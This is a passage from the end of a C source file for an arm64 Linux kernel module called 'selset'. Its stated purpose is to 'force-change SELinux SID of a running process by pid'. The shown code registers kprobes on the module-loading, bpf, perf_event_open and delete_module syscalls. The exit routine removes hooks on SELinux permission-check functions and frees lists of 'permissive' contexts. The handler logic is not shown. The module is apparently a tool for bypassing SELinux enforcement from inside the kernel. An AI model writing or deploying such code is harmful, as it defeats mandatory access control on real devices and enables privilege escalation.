        kp_init_module.symbol_name = "__arm64_sys_init_module";
        kp_init_module.pre_handler = sys_init_module_pre;
        ret = register_kprobe(&kp_init_module);
        if (ret < 0) pr_warn("selset: init_module kprobe failed (%d)\n", ret);

        kp_finit_module.symbol_name = "__arm64_sys_finit_module";
        kp_finit_module.pre_handler = sys_finit_module_pre;
        ret = register_kprobe(&kp_finit_module);
        if (ret < 0) pr_warn("selset: finit_module kprobe failed (%d)\n", ret);

        kp_bpf.symbol_name = "__arm64_sys_bpf";
        kp_bpf.pre_handler = sys_bpf_pre;
        ret = register_kprobe(&kp_bpf);
        if (ret < 0) pr_warn("selset: bpf kprobe failed (%d)\n", ret);

        kp_perf.symbol_name = "__arm64_sys_perf_event_open";
        kp_perf.pre_handler = sys_perf_event_open_pre;
        ret = register_kprobe(&kp_perf);
        if (ret < 0) pr_warn("selset: perf_event_open kprobe failed (%d)\n", ret);

        kp_delmod.symbol_name = "__arm64_sys_delete_module";
        kp_delmod.pre_handler = sys_delete_module_pre;
        ret = register_kprobe(&kp_delmod);
        if (ret < 0) pr_warn("selset: delete_module kprobe failed (%d)\n", ret);
    }



    pr_info("selset: loaded, /proc/%s ready\n", PROC_NAME);
    return 0;
}

// function:SelSetExit — unregisters kprobe, cancels work, frees permissive list, removes /proc/selset. calls: unregister_kprobe, cancel_delayed_work_sync, kfree, remove_proc_entry.
static void __exit SelSetExit(void) {
    struct perm_entry *e, *next;
    unregister_kprobe(&g_kp_hasperm);
    unregister_kprobe(&g_kp_hasperm_flags);
    unregister_kprobe(&g_kp_hasperm_noaudit);
    unregister_kprobe(&g_kp_hasperm_xperms);
    unregister_kprobe(&g_kp_compute_av_user);
    if (g_proc) remove_proc_entry(PROC_NAME, NULL);
    e = g_perm_list;
    while (e) {
        next = e->next;
        kfree(e->ctx);
        kfree(e);
        e = next;
    }
    g_perm_list = NULL;
    e = g_kernel_list;
    while (e) {
        next = e->next;
        kfree(e->ctx);
        kfree(e);
        e = next;
    }
    g_kernel_list = NULL;
    {
        struct pid_entry *pe, *pnext;
        pe = g_sys_list;
        g_sys_list = NULL;
        while (pe) { pnext = pe->next; kfree(pe); pe = pnext; }
    }
    pr_info("selset: unloaded\n");
}

module_init(SelSetInit);
module_exit(SelSetExit);
MODULE_LICENSE("GPL");
MODULE_AUTHOR("pro");
MODULE_DESCRIPTION("force-change SELinux SID of a running process by pid");